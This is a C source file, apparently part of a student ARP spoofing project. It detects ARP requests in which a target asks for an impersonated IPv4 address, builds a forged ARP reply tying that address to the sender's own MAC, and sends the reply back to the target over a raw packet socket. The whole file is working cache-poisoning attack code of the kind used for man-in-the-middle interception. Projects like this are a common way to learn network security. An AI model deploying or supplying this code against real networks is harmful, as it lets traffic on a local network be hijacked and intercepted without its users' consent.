#include <arpa/inet.h>
#include <errno.h>
#include <linux/if_ether.h>
#include <linux/if_packet.h>
#include <stdio.h>
#include <string.h>
#include <sys/socket.h>
#include "network.h"

/*
* A matching request is the target (cfg->tha at cfg->tpa) asking "who has"
* the IPv4 address we impersonate (cfg->spa). spa/tpa are stored in network
* byte order by parse_ip(), so they compare directly against wire bytes.
*/
int	arp_request_matches(const t_arp_frame *frame, const t_result *cfg)
{
	if (ntohs(frame->arp.oper) != 1)
		return 0;
	if (frame->arp.spa != cfg->tpa)
		return 0;
	if (frame->arp.tpa != cfg->spa)
		return 0;
	if (memcmp(frame->arp.sha, cfg->tha, 6) != 0)
		return 0;
	return 1;
}

/*
* Forge a reply asserting that cfg->spa (the impersonated IP) lives at
* cfg->sha (our MAC), unicast straight back to the target's hardware address.
*/
void	build_arp_reply(t_arp_frame *reply, const t_result *cfg)
{
	memset(reply, 0, sizeof(*reply));
	memcpy(reply->eth.mac_dst, cfg->tha, 6);
	memcpy(reply->eth.mac_src, cfg->sha, 6);

	reply->eth.ethertype = htons(ETH_P_ARP);
	reply->arp.htype = htons(1);
	reply->arp.ptype = htons(ETH_P_IP);
	reply->arp.hlen = 6;
	reply->arp.plen = 4;
	reply->arp.oper = htons(2);

	memcpy(reply->arp.sha, cfg->sha, 6);
	reply->arp.spa = cfg->spa;
	memcpy(reply->arp.tha, cfg->tha, 6);
	reply->arp.tpa = cfg->tpa;
}

/*
* Send the forged frame on the same interface the request arrived on.
* For an AF_PACKET SOCK_RAW socket the Ethernet header in the buffer is sent
* verbatim. sockaddr_ll only needs the interface index to pick the egress device.
*/
int	send_arp_reply(int sockfd, int ifindex, const t_arp_frame *reply,
		const t_result *cfg)
{
	struct sockaddr_ll	sll;
	ssize_t				sent;

	memset(&sll, 0, sizeof(sll));
	sll.sll_family = AF_PACKET;
	sll.sll_protocol = htons(ETH_P_ARP);
	sll.sll_ifindex = ifindex;
	sll.sll_halen = 6;

	memcpy(sll.sll_addr, cfg->tha, 6);
	sent = sendto(sockfd, reply, sizeof(*reply), 0,
			(struct sockaddr *)&sll, sizeof(sll));
	if (sent == -1)
	{
		fprintf(stderr, "sendto failed: %s\n", strerror(errno));
		return -1;
	}
	return 0;
}
